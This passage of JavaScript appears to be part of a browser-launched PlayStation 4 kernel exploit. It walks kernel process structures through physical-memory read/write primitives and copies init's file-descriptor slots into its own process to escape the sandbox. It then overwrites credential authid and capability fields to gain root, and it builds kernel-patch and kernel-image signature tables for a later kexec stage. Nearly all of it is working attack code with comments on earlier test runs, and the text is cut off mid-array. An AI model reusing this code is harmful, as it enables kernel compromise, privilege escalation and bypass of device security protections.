                    // ---- 3. p_threads: find td_ucred empirically ----------
                    // TAILQ_HEAD p_threads is at proc+0x10 (proc_init does
                    // a1[2]=0; a1[3]=a1+2), and td_plist.tqe_next is at
                    // thread+0x10 in stock FreeBSD 9. Scan each thread's head
                    // for a qword equal to our p_ucred.
                    RA.DX.threads = [];
                    if (ova) {
                      var tnh = p.read4(ova.add32(ooff + 0x14)) >>> 0;
                      var tnl = p.read4(ova.add32(ooff + 0x10)) >>> 0;
                      var tcur = (tnh === DH) ? tnl : 0;
                      var tguard = 0;
                      var UCL = parseInt(RA.OURS.ucred_phys, 16) >>> 0;
                      while (tcur && tguard < 24) {
                        tguard++;
                        var tpg = (tcur / 65536) | 0, toff = tcur - tpg * 65536;
                        if ((toff + 0x208) > 0x10000) {
                          RA.DX.threads.push({ phys: h32(tcur),
                            err: "straddles a page" }); break; }
                        var tva = haveVA(tpg) || onepage["o" + tpg];
                        if (!tva) {
                          var TR = reaim([dOf(tpg * 65536)], "td" + tguard);
                          if (!TR.OK) { RA.DX.threads.push({ phys: h32(tcur),
                            err: "map: " + TR.ERR }); break; }
                          onepage["o" + tpg] = TR.va;
                          tva = TR.va;
                        }
                        var tb = tva.add32(toff);
                        p.read4(tva.add32(0x800));
                        var hitsU = [], dmp = [];
                        for (var tq = 0; tq + 8 <= 0x200; tq += 8) {
                          var thi = p.read4(tb.add32(tq + 4)) >>> 0;
                          if (thi !== DH) continue;
                          var tlo = p.read4(tb.add32(tq)) >>> 0;
                          dmp.push(h32(tq) + "=" + h32(tlo));
                          if (tlo === UCL) hitsU.push(h32(tq));
                        }
                        var tnext_h = p.read4(tb.add32(0x14)) >>> 0;
                        var tnext_l = p.read4(tb.add32(0x10)) >>> 0;
                        var trec = { phys: h32(tcur),
                                     td_proc: hx(p.read4(tb.add32(0x0c)) >>> 0,
                                                 p.read4(tb.add32(0x08)) >>> 0),
                                     ucred_at: hitsU,
                                     dmap: dmp,
                                     next: (tnext_h === DH) ? h32(tnext_l) : null };
                        RA.DX.threads.push(trec);
                        CK("DX-THREAD", "thread " + tguard + " at " + h32(tcur)
                           + " td_proc " + trec.td_proc
                           + " our p_ucred appears at offset(s) ["
                           + hitsU.join(" ") + "]"
                           + " ; DMAP qwords: " + dmp.slice(0, 18).join(" "));
                        tcur = (tnext_h === DH) ? tnext_l : 0;
                      }
                      CK("DX-THREADS-DONE", RA.DX.threads.length
                         + " thread(s) of our proc inspected");
                    }
                    RA.DX.FINAL_UID = callAddr(WANT[24].addr).i32|0;
                    RA.DX.ROOT = (RA.DX.FINAL_UID === 0);
                    CK("DX-FINAL", "getuid() at the end of the fire: "
                       + RA.DX.FINAL_UID + "  ROOT=" + RA.DX.ROOT);
                    // ================= ESCALATION STAGES ==============
                    var FD_OFF = 0x48;              // p_fd, measured in AM
                    RA.ES = { ok: false };

                    function mapPhysPage(ph, tag){
                      var pgn = (ph / 65536) | 0;
                      var hit = haveVA(pgn) || onepage["o" + pgn];
                      if (hit) return { ok: true, va: hit,
                                        off: ph - pgn * 65536, cached: true };
                      var RRm = reaim([dOf(pgn * 65536)], tag);
                      if (!RRm.OK) return { ok: false, err: RRm.ERR };
                      onepage["o" + pgn] = RRm.va;   // ⛔ never pagemap
                      return { ok: true, va: RRm.va,
                               off: ph - pgn * 65536, cached: false };
                    }
                    function qw(va, o){
                      return { hi: p.read4(va.add32(o + 4)) >>> 0,
                               lo: p.read4(va.add32(o)) >>> 0,
                               s: hx(p.read4(va.add32(o + 4)) >>> 0,
                                     p.read4(va.add32(o)) >>> 0) };
                    }
                    // read a proc's p_fd and the first 9 qwords of the
                    // struct filedesc it points at
                    function fdOf(procPhys, tag){
                      var o = { procPhys: h32(procPhys) };
                      var mp1 = mapPhysPage(procPhys, tag + "p");
                      if (!mp1.ok) { o.err = "proc page: " + mp1.err; return o; }
                      p.read4(mp1.va.add32(0x800));
                      var fdp = qw(mp1.va, mp1.off + FD_OFF);
                      o.p_fd = fdp.s;
                      if (fdp.hi !== DH) { o.err = "p_fd is not a DMAP pointer";
                        return o; }
                      o.p_fd_phys = h32(fdp.lo);
                      var mp2 = mapPhysPage(fdp.lo, tag + "f");
                      if (!mp2.ok) { o.err = "filedesc page: " + mp2.err;
                        return o; }
                      if ((mp2.off + 0x50) > 0x10000) {
                        o.err = "filedesc straddles a page"; return o; }
                      p.read4(mp2.va.add32(0x800));
                      o.slots = [];
                      for (var fq = 0; fq <= 0x40; fq += 8)
                        o.slots.push(qw(mp2.va, mp2.off + fq));
                      o.va = mp2.va; o.off = mp2.off;
                      o.ok = true;
                      return o;
                    }

                    // Export the physical-memory helpers so the SAFE
                    // RELEASE stage at the end of the fire can resolve a pool
                    // object from an fd. reaim/haveVA/onepage/dOf stay live
                    // there because A, V and W are kept open.
                    RA.MAPP = mapPhysPage; RA.QWR = qw;
                    RA.DHI = DH; RA.FDOF = fdOf;

                    // ---- S1: init's filedesc vs ours --------------------
                    var initProc = null;
                    for (var sp = 0; sp < RA.procs.length; sp++)
                      if (RA.procs[sp].pid === 1) initProc = RA.procs[sp];
                    RA.ES.initFound = !!initProc;
                    if (initProc) {
                      RA.ES.init = fdOf(parseInt(initProc.phys, 16) >>> 0, "init");
                      RA.ES.ours = fdOf(parseInt(RA.OURS.phys, 16) >>> 0, "ours");
                      if (RA.ES.init.ok && RA.ES.ours.ok) {
                        RA.ES.diff = [];
                        for (var dq = 0; dq < RA.ES.init.slots.length; dq++) {
                          var A1 = RA.ES.init.slots[dq], B1 = RA.ES.ours.slots[dq];
                          RA.ES.diff.push({ off: h32(dq * 8),
                            init: A1.s, ours: B1.s,
                            same: (A1.hi === B1.hi && A1.lo === B1.lo) });
                        }
                        var dl = [];
                        for (var dz = 0; dz < RA.ES.diff.length; dz++)
                          dl.push(RA.ES.diff[dz].off + (RA.ES.diff[dz].same
                                  ? "=same" : (" init " + RA.ES.diff[dz].init
                                               + " ours " + RA.ES.diff[dz].ours)));
                        CK("ES1-FILEDESC", "init p_fd " + RA.ES.init.p_fd
                           + " ours " + RA.ES.ours.p_fd);
                        CK("ES1-SLOTS", "filedesc slot compare: " + dl.join(" | "));
                      } else {
                        CK("ES1-FILEDESC", "could not read both filedescs: init "
                           + (RA.ES.init.err || "ok") + " / ours "
                           + (RA.ES.ours.err || "ok"));
                      }
                    } else {
                      CK("ES1-FILEDESC", "pid 1 was not among the "
                         + RA.procs.length + " procs we walked");
                    }

                    // ---- S2: what can we open right now? ----------------
                    var PATHS = ["/", "/dev", "/system", "/system_ex", "/mnt",
                                 "/mnt/sandbox", "/mnt/usb0", "/user", "/data",
                                 "/preinst", "/update", "/host", "/app0",
                                 "/system/common/lib", "/system/priv/lib"];
                    var pbuf = alloc(0x200);
                    function tryOpen(path){
                      for (var ci = 0; ci < path.length; ci++)
                        pbuf.u8[ci] = path.charCodeAt(ci) & 0xff;
                      pbuf.u8[path.length] = 0;
                      var fd = callAddr(WANT[5].addr, pbuf.addr, 0x20000, 0).i32|0;
                      var rec = { path: path, fd: fd, errno: (fd < 0) ? E() : 0 };
                      if (fd >= 0) {
                        if (WANT[272]) {
                          var db = alloc(0x1000);
                          var n272 = callAddr(WANT[272].addr, fd, db.addr,
                                              0x1000).i32|0;
                          rec.getdents = n272;
                          if (n272 > 0) {
                            var names = [], q = 0;
                            while (q + 8 < n272 && names.length < 24) {
                              var reclen = db.u8[q + 4] | (db.u8[q + 5] << 8);
                              // struct dirent: d_reclen +4(u16),
                              // d_type +6(u8), d_namlen +7(u8)
                              var nlen = db.u8[q + 7];
                              if (reclen <= 0 || q + reclen > n272) break;
                              var nm = "";
                              for (var nq = 0; nq < nlen; nq++)
                                nm += String.fromCharCode(db.u8[q + 8 + nq]);
                              names.push(nm);
                              q += reclen;
                            }
                            rec.names = names;
                          }
                        }
                        callAddr(WANT[6].addr, fd);
                      }
                      return rec;
                    }
                    function sweepPaths(tag){
                      var rows = [], line = [];
                      for (var pi = 0; pi < PATHS.length; pi++) {
                        var rr2 = tryOpen(PATHS[pi]);
                        rows.push(rr2);
                        line.push(rr2.path + (rr2.fd >= 0
                          ? (" OK" + (rr2.names ? ("[" + rr2.names.join(",") + "]")
                                                : ""))
                          : (" e" + rr2.errno)));
                      }
                      CK(tag, line.join("  "));
                      return rows;
                    }
                    RA.ES.paths_before = sweepPaths("ES2-PATHS-BEFORE");

                    // ---- S3: copy init's differing slots into ours ------
                    RA.ES.escape = { attempted: false };
                    if (RA.ES.init && RA.ES.init.ok && RA.ES.ours
                        && RA.ES.ours.ok) {
                      var wrote = [];
                      for (var ws = 0x10; ws <= 0x20; ws += 8) {
                        var idx = ws / 8;
                        var SRC = RA.ES.init.slots[idx];
                        var DST = RA.ES.ours.slots[idx];
                        if (SRC.hi !== DH) continue;            // must be DMAP
                        if (SRC.hi === DST.hi && SRC.lo === DST.lo) continue;
                        p.write4(RA.ES.ours.va.add32(RA.ES.ours.off + ws),
                                 SRC.lo);
                        p.write4(RA.ES.ours.va.add32(RA.ES.ours.off + ws + 4),
                                 SRC.hi);
                        wrote.push(h32(ws) + ":" + DST.s + "->" + SRC.s);
                      }
                      p.read4(RA.ES.ours.va.add32(0x800));
                      var vback = [];
                      for (var vs = 0x10; vs <= 0x20; vs += 8)
                        vback.push(h32(vs) + "="
                          + qw(RA.ES.ours.va, RA.ES.ours.off + vs).s);
                      RA.ES.escape = { attempted: true, wrote: wrote,
                                       readback: vback };
                      CK("ES3-ESCAPE", (wrote.length
                         ? ("copied init's slots " + wrote.join(" "))
                         : "no slot needed copying")
                         + " ; now " + vback.join(" "));
                    } else {
                      CK("ES3-ESCAPE", "skipped -- the filedesc compare did "
                         + "not complete, nothing written");
                    }

                    // ---- S4: same sweep, one variable changed -----------
                    RA.ES.paths_after_escape = sweepPaths("ES4-PATHS-AFTER-FD");

                    // ---- S5: the Sony capability fields -----------------
                    // read 0x58..0xff first, then write, then read back.
                    RA.ES.caps = { attempted: false };
                    p.read4(uva.add32(0x800));
                    var NCR = ((uoff + 0x100) <= 0x10000) ? 64 : 32;
                    RA.ES.caps.nread = NCR;
                    RA.ES.caps.before = dws(uva, NCR);
                    CK("ES5-CRED-WIDE", "cred 0x40.."
                       + h32(NCR * 4 - 4) + " (" + NCR + " dwords): "
                       + RA.ES.caps.before.slice(16, NCR).join(" "));
                    var okA = (RA.ES.caps.before[22] === "0x10000011")
                           && (RA.ES.caps.before[23] === "0x38000000");
                    RA.ES.caps.gate_authid = okA;
                    if (okA) {
                      RA.ES.caps.attempted = true;
                      // public PS4 scene constants -- مرجح, verified by effect
                      p.write4(uva.add32(0x58), 0x00000013);
                      p.write4(uva.add32(0x5c), 0x48010000);
                      p.write4(uva.add32(0x60), 0xffffffff);
                      p.write4(uva.add32(0x64), 0xffffffff);
                      p.write4(uva.add32(0x68), 0xffffffff);
                      p.write4(uva.add32(0x6c), 0xffffffff);
                      p.read4(uva.add32(0x800));
                      RA.ES.caps.after = dws(uva, 64);
                      RA.ES.caps.authid_now = RA.ES.caps.after[23] + ":"
                                            + RA.ES.caps.after[22];
                      RA.ES.caps.WROTE = (RA.ES.caps.after[22] === "0x13")
                                      && (RA.ES.caps.after[23] === "0x48010000")
                                      && (RA.ES.caps.after[24] === "0xffffffff");
                      CK("ES5-CAPS", "authid " + RA.ES.caps.authid_now
                         + " caps0 " + RA.ES.caps.after[25] + ":"
                         + RA.ES.caps.after[24]
                         + " caps1 " + RA.ES.caps.after[27] + ":"
                         + RA.ES.caps.after[26]
                         + "  WROTE=" + RA.ES.caps.WROTE);
                    } else {
                      CK("ES5-CAPS", "authid did not read back as ours ("
                         + RA.ES.caps.before[23] + ":" + RA.ES.caps.before[22]
                         + ") -- nothing written");
                    }

                    // ---- S6: the controls -------------------------------
                    RA.ES.ctl6 = {};
                    function callOpt(n){
                      if (!WANT[n]) return { skipped: true };
                      var av = [WANT[n].addr];
                      for (var qi = 1; qi < arguments.length; qi++)
                        av.push(arguments[qi]);
                      var rr3 = callAddr.apply(null, av);
                      return { ret: rr3.i32|0, errno: E() };
                    }
                    RA.ES.ctl6.uid = callAddr(WANT[24].addr).i32|0;
                    RA.ES.ctl6.prio_set = callOpt(96, 0, 0, -20);
                    RA.ES.ctl6.prio_get = callOpt(100, 0, 0);
                    RA.ES.ctl6.prio_restore = callOpt(96, 0, 0, 0);
                    RA.ES.ctl6.PRIO_FLIPPED =
                      (RA.ES.ctl6.prio_set.ret === 0);
                    CK("ES6-CONTROL", "uid " + RA.ES.ctl6.uid
                       + " ; setpriority(-20) ret "
                       + JSON.stringify(RA.ES.ctl6.prio_set.ret)
                       + " errno " + JSON.stringify(RA.ES.ctl6.prio_set.errno)
                       + " ; getpriority " + JSON.stringify(RA.ES.ctl6.prio_get.ret)
                       + "  => capabilities " + (RA.ES.ctl6.PRIO_FLIPPED
                          ? "OPENED THE PRIVILEGE (was EACCES at uid 0 alone)"
                          : "did NOT open PRIV_SCHED_SETPRIORITY"));
                    RA.ES.paths_after_caps = sweepPaths("ES6-PATHS-AFTER-CAPS");
                    RA.ES.ok = true;

                    // ===================================================
                    // == THE KEXEC SITES -- EVERY ADDRESS WALKED FOR   ==
                    // == THIS BOOT. NO CARRIED-IN PHYSICAL CONSTANT.   ==
                    //
                    // Fire AW proved why this rewrite exists. The console
                    // had been REBOOTED, not just the browser, and the
                    // block refused to run:
                    //   KX-EXC  DMAP high half 0xffffc545 != 0xffff8470
                    //           -- DIFFERENT BOOT, every physical address
                    //           is stale
                    // Nothing was written, which was the right answer --
                    // but a gate that only refuses is half a tool. The
                    // page-directory address and the kernel text base are
                    // now DERIVED, so the fire is correct on any boot:
                    //
                    //   p_vmspace + 0x200 = pm_pml4      (pmap_activate
                    //      82262C40: mov rcx,[rax+200h]; mov cr3,rcx, and
                    //      0x1E0+0x20 is the stock FreeBSD 9 pm_pml4 slot)
                    //   pm_pml4 is OUR page table, and pmap_pinit copies
                    //      the kernel upper half into every user pmap, so
                    //      it resolves kernel VAs
                    //   text base = 0x82200000 + slide, and the slide came
                    //      from the allproc head's own le_prev this run
                    //
                    // The i3 index is a worked example of why: last boot it
                    // was 510, this boot the text VA is 0xd6fd8000 whose
                    // bits 30..38 give 511. A carried constant would have
                    // walked into the wrong page directory and read
                    // plausible garbage.
                    // ===================================================

                    CK("DX-VERDICT", "SHARED=" + RA.DX.SHARED
                       + " CONTROL_COHERENT="
                       + (RA.DX.ctl ? RA.DX.ctl.COHERENT : "n/a")
                       + " threads=" + RA.DX.threads.length);
                  } else {
                    CK("R-NOWRITE", "the five gates did not all pass; "
                       + "NOTHING was written to kernel memory");
                  }
                }
              } else {
                CK("R-NOPROC", "our pid " + RA.MYPID + " was not reached: "
                   + RA.procs.length + " struct proc found, "
                   + RA.bfs.length + " BFS rounds. Nothing was written.");
              }
              // ⭐ THE SAFE RELEASE RUNS HERE, BEFORE THE KEXEC STAGE.
              // MEASURED fire BG: by the time the old post-kexec call ran,
              // reaim was already dead -- W answered activeB 0x333, i.e.
              // 819 x 64 KiB had already been mapped, and the very next
              // forge returned "freeB 0x0 != wanted 0x1", so even the
              // walker self-test could not finish. The pin needs at most
              // four fresh pages (fd slot + up to three struct file
              // pages), so it has to spend them while the engine is still
              // young. Nothing later in the fire can undo it: with
              // f_count pinned, fdrop never reaches fo_close at all.
              // ======================================================
              // The kexec stage runs REGARDLESS of the cred gate.
              //
              // Fire AX run 1 produced nothing at all, and the reason was
              // that the previous fire had SUCCEEDED: this process was
              // already uid 0 with authid 0x48010000:0x13 and caps
              // 0xffffffff, so the gate -- which checks for the STOCK
              // cred -- answered `authid false => WRITE false`, took the
              // R-NOWRITE branch, and skipped everything nested under it,
              // the kexec block included.
              //
              // That gate is right to refuse a SECOND cred write it cannot
              // recognise. It has nothing to say about patching the kernel
              // image: this stage needs only RA.slide and
              // RA.OURS.vmspace, both of which are derived either way.
              // ======================================================
              if (RA && RA.cap_blocks && (RA.cap_blocks - RA.cursor) > 600) {
              // Wrapped in its own function on purpose. This
              // block declares 117 locals inside a harness that
              // already has hundreds, and `var` is FUNCTION
              // scoped -- a reused name here is a silent
              // corruption, not a syntax error. An IIFE makes
              // the whole class impossible instead of auditing
              // it name by name; everything it needs from the
              // outside (RA, p, reaim, dOf, CK, h32, hx, alloc,
              // int64) it only READS.
              (function kexecStage(){
              RA.KX = { step: "start", ok: false, rows: [] };
              try {
                var KX_SITES = [[1168, "ffffffff", "00000000"], [1205, "7213", "eb00"], [1209, "750f", "eb00"], [1218, "7269", "eb69"], [2765, "7617", "eb17"], [1799828, "0f84c0000000", "90e9c0000000"], [1801171, "0f850b020000", "eb040b020000"], [1801187, "0f84fb010000", "eb04fb010000"], [1801219, "0f8481010000", "90e981010000"], [1801288, "0f8239010000", "90e939010000"], [2076234, "33", "37"], [2076237, "33", "37"], [2873869, "7617", "eb17"], [2873937, "761b", "eb1b"], [2874061, "7617", "eb17"], [2874129, "761b", "eb1b"], [2874557, "7617", "eb17"], [2875757, "7617", "eb17"], [2875965, "7617", "eb17"], [3132972, "0f85ad070000", "eb04ad070000"], [3744422, "742a", "eb2a"], [3925760, "554889e5", "4831c0c3"], [6458052, "7407", "eb00"], [6460335, "7541", "eb00"], [4357616, "0f8e2d010000", "90e92d010000"], [17837440, "00000000", "02000000"], [17837448, null, null], [17837484, "04000000", "01000000"]];
                var KX_INV = [[0x1c0,"0f01f86548892425"],
                              [0x1c8,"a8020000"],[0x170a56,"ff26"]];
                // ---- 0. WHERE IS THE KERNEL IMAGE THIS BOOT? --
                // Fire AY measured KERNEL HITS 0. The scan's sweep is a
                // FIXED 16 MiB window; last boot the image happened to
                // be inside it and this boot it is not. So stop relying
                // on that coincidence and hunt.
                //
                // 32 signatures, one per 64 KiB slot of the kernel's
                // first 2 MiB, each 32 bytes and verified UNIQUE in the
                // whole 20,080,272-byte ELF. The image base is 64 KiB
                // aligned, so a 2 MiB probe grid lands on exactly one of
                // the 32 slots -- wherever the base is. Two reads per
                // page prefilter, full 32-byte compare only on a hit.
                RA.KX.step = "hunt";
                // 128 signatures, one per 16 KiB slot across the
                // kernel's first 2 MiB -- i.e. EVERY 16 KiB offset in a
                // whole 2 MiB period. Each is the shortest byte run at
                // that exact rva that occurs ONCE in the 20,080,272-byte
                // ELF (32 B for 127 of them, 1024 B for rva 0xb8000).
                //
                // Why that is sufficient, stated as the invariant:
                // write KPB = Q*2MiB + r. On a 2 MiB probe grid the page
                // at ph = KPB + R is grid-aligned exactly when
                // R == (2MiB - r) mod 2MiB, and because the table holds
                // EVERY multiple of 16 KiB below 2 MiB, that R is always
                // in it -- for any 16 KiB-aligned base, anywhere.
                // One dword read per page prefilters; the full compare
                // runs only on a hit. Simulated against the real ELF for
                // 69 bases including the three that a 64 KiB-granular
                // table missed: 69/69 exact.
                var KSIG = [[0,"7f454c4602010109000000000000000002003e000100000010a42682ffffffff"],[16384,"488d34d1488bb900080000488d154ee8a501e8898119004889df4c89febaab00"],[32768,"4001488d35478d51014489fa488d1cc5080000004889dfe8041500004885c049"],[49152,"ba22020000e8361a02004c8d2d8f0e75024c8ba520ffffff4d85f60f8518f8ff"],[65536,"4885ff7409554889e5f08307015dc390554889e54885ff741bb8fffffffff00f"],[81920,"0000e899a80600498b86d0000000496396d80000004803501048837808007405"],[98304,"488d156a2f7600488d4dcc4889df89c6e83bc53900837dcc0074684c89e7e8dd"],[114688,"4c89ff4c89f6ba8c01000089d941b8040000004883c4085b415e415f5dffe090"],[131072,"ffff4889dee8e6d57400488d35f2c07500bf83000000eb20e8a3cf7400488d3d"],[147456,"031349833800740881227fffffffeb07ed257fffffffefba8401000003174803"],[163840,"eb20e8b94f7400488d3df4ffffff4889dee8da557400488d35d04a7500bf1700"],[180224,"0000010f85e0000000488b86700100004889f7488d4ddf4c89f231f6488b8080"],[196608,"554889e54156534c89c383fa03742483fa0475634889dfe8548711004889df48"],[212992,"1b410fb697a2000000498db580000000e88b9a2800488b7d984189c64885ff74"],[229376,"3b4de0750b4883c4185b415e415f5dc3e83b0c69000f0b909090909090909090"],[245760,"00005dc3909090909090909090909090554889e54156534989fe488d3dde3e74"],[262144,"40280fb6480289ca80ca80f64003030fb6c20f45c1d0c0241f0f84e205000048"],[278528,"80f64003030fb6c14c8db417f875ffff4c8d2c17488d55b80f45c64c89f7d0c0"],[294912,"554889e5b8ff0000005dc39090909090554889e541574156415453488b0d7e1d"],[311296,"488d34c8e8970115004889c34c89e74489f6ba1e000000b9603f0000e9160200"],[327680,"e74c89feba9c010000e862d6fdffeb90488d7dc048c745c03c00000048c745c8"],[344064,"7200badd000000e8d497fdff488d05fd802702488b184885db74614c8d25aaff"],[360448,"89059a44ad01e8b50000004885c00f84860000004889c74989c6e82101000048"],[376832,"4db077ac837dc40074a689f181e1ffff1f004885c975994883e8804c39e87790"],[393216,"19000031f6e8b6923100488b4dc84885c90f84c00000004c8b3512c5ac014c8b"],[409600,"488b0b483b4df075074883c4185b5dc3e83b4c66000f0b909090909090909090"],[425984,"554889e58b47708d4c32ff39c873138b477039f0720f8b4770f7d001f0014724"],[442368,"488d4008480f4445c8488908488b03488b4b08488901c7432c01000000488b73"],[458752,"00488b3031c0e8850a2700488b7b50488d355a5f9e01e8c596f9ff41bf160000"],[475136,"000031f64889dae8b4523000488bbde0feffff4889debaf30200004883c710e8"],[491520,"00004c89e7e8165925004c89e7c78578fbffff02000000e8d45e2500488db5cc"],[507904,"83f8040f845f01000083f8150f840c04000083f8160f85e90700004c89e7e8bd"],[524288,"f6e8ba952f00498b0424483b45d0750f4883c4185b415c415d415e415f5dc3e8"],[540672,"7000e809c10b00498b34248b86ec00000083e0fd8986ec000000498b3c248b87"],[557056,"58287510488b4b0848894828498b8424b0000000ff88dc0000004889dfbe0700"],[573440,"c1e2084801d7ba00010000e8b01a2300498bbdb0000000488d15a2bf6f00b992"],[589824,"488d356d806f00bf93020000eb20e8adcf6d00488d3df4ffffff4c89f6e8ced5"],[606208,"c0741f4189dc662e0f1f8400000000003958480f8483000000488b40204885c0"],[622592,"00b9b310000031f6e8b3122e00bf70000000488d3547524901ba02000000e8fd"],[638976,"554889e54157415641554154534883ec18488b87b80100004989fc4885c00f84"],[655360,"5dc049c78788000000ffffffff49c78780000000ffffffff6641c7474effffc7"],[671744,"4c89f74c89fab9c502000031f6e8fe4f2d0041ffcc75e985db7524488d052e82"],[688128,"31f6e809102d0048b80b000000010000004c89f74c89fab92d01000031f64889"],[704512,"fb6d00bf3b0000004c89ea31c0e8de4706000f0be8a70f6c00488d9d30ffffff"],[720896,"488d05d96b98014c89ee488945a84c897db0895db84c8965c0448975c8498b7f"],[737280,"30ffffff754d8b85fcfdffff83f8077526f68510feffff0174178bbd14feffff"],[753664,"00c78578feffff00000000c78538ffffff00000000c7857cfeffff00000000c7853cffffff00000000c78580feffff00000000c78540ffffff00000000c78584feffff00000000c78544ffffff00000000c78588feffff00000000c78548ffffff00000000c7858cfeffff00000000c7854cffffff00000000c78590feffff00000000c78550ffffff00000000c78594feffff00000000c78554ffffff00000000c78598feffff00000000c78558ffffff00000000c7859cfeffff00000000c7855cffffff00000000c785a0feffff00000000c78560ffffff00000000c785a4feffff00000000c78564ffffff00000000c785a8feffff00000000c78568ffffff00000000c785acfeffff00000000c7856cffffff00000000c785b0feffff00000000c78570ffffff00000000c785b4feffff00000000c78574ffffff00000000c785b8feffff00000000c78578ffffff00000000c785bcfeffff00000000c7857cffffff00000000c785c0feffff00000000c7458000000000c785c4feffff00000000c7458400000000c785c8feffff00000000c7458800000000c785ccfeffff00000000c7458c00000000c785d0feffff00000000c7459000000000c785d4feffff00000000c7459400000000c785d8feffff00000000c7459800000000c785dcfeffff00000000c7459c00000000c785e0feffff00000000c745a000000000c785e4feffff00000000c745a400000000c785e8feffff00000000c745a800000000c785ecfeffff00000000c745ac00000000c785f0feffff00000000c745b000000000c785f4feffff00000000c745b400000000c785f8feffff00000000c745b800000000c785fcfeffff00000000c745bc00000000c78500ffffff00000000c745c000000000c78504ffffff00000000c745c400000000c78508ffffff00000000c745c800000000c7850cffffff00000000c745cc0000000048c78550feffff01000000c78510ffffff020000004889b548feffff4c8dad10ffffff48899540feffffba30000000498b76084c89efe828d2110083f8010f84260300004c89ef4c8bad48feffffba300000004c89eee808d2110083f8010f8406030000488bb540feffff488dbd50feffffba30000000e8e7d1110083f8010f84e5020000498b06ba300000008b4804898d14ffffff8b4808898d18ffffff8b480c898d1cffffff8b4810898d20ffffff8b4814898d24ffffff8b4818898d28ffffff8b481c898d2cffffff8b4820898d30ffffff8b4824898d34ffffff8b4828898d38ffffff8b482c898d3cffffff8b4830898d40ffffff8b4834898d44ffffff8b4838898d48ffffff8b483c898d4cffffff8b4840898d50ffffff8b4844898d54ffffff8b4848898d58ffffff8b484c898d5cffffff8b4850898d60ffffff8b48"],[770048,"000000ba02000000e863aefbff488b7dc8e8ea172100eb988b45c4488b4db883"],[786432,"c30fb7f8e897a216008a400b41b6013c0374743c0474263c0a75da488d3dcedb"],[802816,"024869c86766666689c74889ca48c1f92348c1ea3f01d129cf39fe7c134c89ff"],[819200,"ffff488d3547ab9601e8d216f4ff498b4728488dbb70010000ba00040000488b"],[835584,"0000488b4dc009c148894dc041f6c6400f84b0feffff488b45b8488b38488b40"],[851968,"ff4989c14889f88d47ff4898488b04c3488b404048d3f8489949f7fb4939c10f"],[868352,"418d4c050089c8f7f6b80000000039d10f4ed0b0014129d5488945b84585ed7f"],[884736,"0100004189865001000041c786b0010000e8030000e8a6122a00eb86488b45b0"],[901120,"488378280148898d68ffffff0f95c331d2e8fa9f160048c1e307488bb568ffff"],[917504,"0f4883c4485b415c415d415e415f5dc3e83b8c5e000f0b909090909090909090"],[933888,"554889e5488d05b5c296014c8d05f6e90c0248b900000000020000008b0083e0"],[950272,"50f741bc06090000e9a0000000488b4b0849898eb009000084c048c743100000"],[966656,"41837d7c000f84f50000004183bd80000000000f84e70000004c89f7be4c0000"],[983040,"54c9c5f359d1c5e35cd2c5fb58d9c5fb58c0c5f358c9c5eb5ed3c5fb105de0c5"],[999424,"ff83b8a0000000007e1a450fb65807eb18488bb5a8feffff4c8bad78feffff45"],[1015808,"be280000004c89ffe8f3591c00be100000004889dfe8e6591c00488bbdc8feff"],[1032192,"554889e54157415653504c8d3de96f69004c8d35283d0a024889fbbabb000000"],[1048576,"89dfffd0e937ffffff498b5f484885db0f84e30000004d8d77504c8d255ffe09"],[1064960,"feffff3d000200000f84ebfeffffe98f0000003d011300000f84fd0100003d00"],[1081344,"4531c04531c9ff10488b43384c89f74885c07404ffd0eb03ff5308488b3d06ba"],[1097728,"f231c94531c04531c9ff10488b83c00100004c89f74885c07404ffd0eb03ff5308488b3d30d6920189c34885ff741948"],[1114112,"89f2e8b9922600488d3dd2c212024c89f6ba3b010000e83539f9ff4c8d3d7ece"],[1130496,"010000e828f3290085c00f845cffffff4585e47445488bb3c00000004885f674"],[1146880,"41837f30000f84ba000000498d47404c8d25e4d067004c8d2dd3509201488945"],[1163264,"8846048a4306418846058a4305418846068a4304418846078a430b418846088a430a418846098a43094188460a8a43084188460b8a430f4188460c8a430e4188460d8a430d4188460e8a430c4188460f8a4313418846108a4312418846118a4311418846128a43104188461331c04883c4085b415e415f5dc30f1f8000000000"],[1179648,"bf010000004889d64889d3e8503300004889da85c0741a89c3488d3d9f856700"],[1196032,"554889e54157415641554154534883ec1881fe600100000f85a10200000fb747"],[1212416,"c208480393d097000085c0488b83c8970000740e4885c07422b8fffeffff2302"],[1228800,"83fa027278b99d5504804839ce0f84a2000000b97f5510804839ce0f85d90000"],[1245184,"c04c89fee8870a1b0085db0f8468080000488d3daca1660089de31c0e86f0a1b"],[1261568,"686600488d1538686600480f44f031c0e87bca1a0041c7475410000000eb7383"],[1277952,"415d415e415f5dc39090909090909090554889e54157415641554154534883ec1885d248c707000000000f8ec1010000"],[1294336,"0fb65a01488b8d38ffffffc1e3034883c2020f84930000000fb681a200000083"],[1310720,"b81b0000004139cd0f8fb800000066837b0c00b8160000000f85a80000004963"],[1327104,"94000000488d3d8d8965004c89ee31c0e87bca1900b809000000488b55b0eb02"],[1343488,"d2909090909090909090909090909090554889e5415741564154538b46504989"],[1359872,"89442430488b83a80000004883c044486300488d15172265004c89ffb9f80100"],[1376256,"8b84b7b80000004189df4983c6044431e04131c78984b7d00000004489bcb7d4"],[1392640,"498b0e488b51284883c12848894a30eb234c89f74c89fee8b4000000eb23498b"],[1409024,"304585c90f8e990f000048b900000000000800004821c10f84860f00004989fd"],[1425408,"880200004c89fae84400000083f816740485c075288bb3a40000004883c3484c"],[1441792,"85c0752b8b4b304c8d73200f1f440000ffc14c89f74889de894b30e8f0752b00"],[1458176,"401881a0300400007fffffffb808000000488bbdb8feffffe9eafbffffe82e4c"],[1474560,"3b4dd00f85760d00004881c4980100005b415c415d415e415f5dc3488b45a831"],[1490944,"4c8d2d0912160241837d00007415488d051b121602bb2d0000008338000f844b"],[1507328,"140085c0751c41ffc64539e67d14488b75c84983c7104c89ef4885f675a2eb02"],[1523712,"050000004883c4085b415c415d415e415f5dc390909090909090909090909090"],[1540096,"ba3713000089c3e844b9f2ff83e3cf4c89e74c89fab91313000031f683cb10e8"],[1556480,"3a0f00000fb7020fb7c009f0410186f4300000488b074883780800488b501074"],[1572864,"554889e5488bb930010000e86032230085c0740431c05dc3e833082a0031c985"],[1589248,"148d040248ffc04889050a8d040248898310010000e99e00000048c700000000"],[1605632,"0485380000003d01080000440f4cf8488d0d72af0a024c8975900fb747204989"],[1622016,"6683b920010000017510488d35e8c46100eb2f488d1d860e5d02488b0b483b4d"],[1638400,"f64c89fae807901e00498b86c8000000488b8d70ffffff4c89fa31f68a80a000"],[1654784,"eb0cc5ea58c9c5fa59c9c5fa5cc15b415e5dc390909090909090909090909090"],